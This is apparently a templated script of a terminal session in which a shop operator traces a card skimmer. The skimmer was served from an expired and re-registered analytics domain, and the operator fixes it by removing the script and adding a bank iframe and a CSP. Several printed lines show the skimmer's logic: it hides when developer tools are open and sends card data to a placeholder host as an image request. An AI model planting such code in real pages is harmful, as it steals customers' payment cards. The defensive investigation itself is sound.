%title Checkout page
%about a script on the payment page that copies along
%group defense
%let h = @{pick jquery-cdn;fontstatic;tag-metrics}.example
%let js = @{hex 8}
%log a customer: "my card was abused right after i bought something from you"
%cd ~/cases/skimmer
$ mkdir -p cases/skimmer && cd $_ && curl -s https://shop.@{dom}/checkout | grep -oE '<script[^>]*src="[^"]+"' | sed 's/.*src=//' | tee now.txt
%wait .5 1.4
"/static/app.@{js}.js"
"/static/checkout.js?v=@{int 100 400}"
"https://js.paybank.example/v3/"
"https://stats.@{org}-tools.example/s.js"
%thought nothing strange at first sight. but a page can look different for me than for a customer
$ for ua in 'curl/8' 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/143' 'Mozilla/5.0 (iPhone; CPU iPhone OS 19_1 like Mac OS X)'; do curl -s -A "$ua" -b 'cart=1' https://stats.@{org}-tools.example/s.js | sha256sum | cut -c1-16; done
%wait 1 3
@{hex 16}
@{red @{hex 16}}
@{red @{hex 16}}
%thought the statistics script is another one for a real browser with something in the cart. there we go
$ curl -s -A 'Mozilla/5.0 (Windows NT 10.0) Chrome/143' -b cart=1 https://stats.@{org}-tools.example/s.js | npx -y js-beautify > s.js; wc -l s.js; grep -nE 'checkout|querySelector|https|setInterval|devtools' s.js
%wait 3 6
@{int 210 400} s.js
@{int 160 170}: if (!/checkout|pay/.test(location.pathname)) return;
@{int 171 175}: if (window.outerWidth - window.innerWidth > 160) return; // devtools
@{int 176 180}: const f = document.querySelector("#payment form");
@{int 188 195}: new Image().src = "https://@{h}/p.gif?" + btoa(d);
%thought it stays quiet when developer tools are open. because then somebody is looking. and it sends the card number as a request for a picture
$ curl -sI https://stats.@{org}-tools.example/ | grep -iE 'server|x-amz|last-mod'; dig +short stats.@{org}-tools.example; whois @{org}-tools.example | grep -iE 'registrar:|creation'
%wait 1 3
server: nginx
last-modified: @{ago 17d %a, %d %b %Y} 02:@{int 10 59}:11 GMT
@{evil}
Registrar: Cheap Names Ltd
Creation Date: @{red @{ago 19d %Y-%m-%d}}
%thought that domain is nineteen days old! we used it for years. so our own contract ran out and somebody else bought the name
$ grep -rn '@{org}-tools' ~/inventory/domains.csv ~/src/shop/templates | cut -c1-110
/home/@{me}/inventory/domains.csv:14:@{org}-tools.example,@{ago 1200d %Y-%m-%d},@{p8} (left),"old statistics, stop"
/home/@{me}/src/shop/templates/base.html:88:  <script src="https://stats.@{org}-tools.example/s.js" async></script>
%thought nobody attacked our server. we invited a stranger to write javascript on our payment page, by not removing one line
$ ssh @{server} "sudo sed -i.bak '/@{org}-tools/d' /srv/shop/templates/base.html && sudo systemctl reload shop" && curl -s -A Mozilla -b cart=1 https://shop.@{dom}/checkout | grep -c '@{org}-tools'
%wait 1 3
0
%thought stopped at @{now %H:%M}. since when, and how many people
$ ssh db01.@{dom} "psql -d shop -At -c \"select count(distinct customer_id) from orders where payment='card' and created between '@{ago 17d %Y-%m-%d} 02:00' and now()\""
%wait 1 3
@{red @{int 300 1400}}
$ grep -n 'payment form' -A9 ~/src/shop/templates/checkout.html | head -12
31:  <div id="payment"><form>
32-    <input name="card" autocomplete="cc-number">
33-    <input name="expiry"> <input name="cvc">
%thought we collect the card number on our own page, while the bank offers a frame for exactly this. in that frame no script of ours can look
%vim checkout.patch
--- a/templates/checkout.html
+++ b/templates/checkout.html
@@ -31,5 +31,4 @@
-  <div id="payment"><form>
-    <input name="card" autocomplete="cc-number">
-    <input name="expiry"> <input name="cvc">
-  </form></div>
+  <iframe id="payment" src="https://js.paybank.example/frame?order={{ order.id }}"
+          sandbox="allow-scripts allow-forms allow-same-origin"></iframe>
--- a/middleware.py
+++ b/middleware.py
@@ -9,3 +9,10 @@
+CSP = "; ".join([
+    "default-src 'self'",
+    "script-src 'self' https://js.paybank.example",
+    "frame-src https://js.paybank.example",
+    "img-src 'self' data:",
+    "connect-src 'self'",
+    "report-uri /csp-report",
+])
%end
$ cd ~/src/shop && git switch -qc payment-frame && patch -sp1 < ~/cases/skimmer/checkout.patch && make test 2>&1 | tail -1 && git commit -qam 'card data only in the frame of the bank, strict CSP' && git push -qu origin HEAD && cd - >/dev/null
%wait 14 26
@{green @{int 210 400} passed} in @{int 11 20}.@{int 10 99}s
$ curl -sI https://staging-shop.@{dom}/checkout | grep -i ^content-security | cut -c1-90
%wait 30 45
content-security-policy: default-src 'self'; script-src 'self' https://js.paybank.example;
$ grep -rhoE 'src="https://[^/"]+' ~/src/*/templates | sort | uniq -c | sort -rn
      @{int 5 9} src="https://js.paybank.example
      2 src="https://www.openmaps.example
      1 src="https://widgets.@{pick reviewbox;chatly;socialwall}.example
%thought two more strangers. ask who still needs those
%notes
card numbers of @{ago 17d %e %B} until tonight, at most @{int 300 1400} customers, went to @{h}
cause: old domain for statistics ran out, somebody bought it 19 days ago
line removed. new checkout with the frame of the bank + csp waits for review
the bank gets the list of cards tonight, so that they can block them. customers get a mail before noon
the domain of every script on the site goes on the calendar
%end
%shownotes
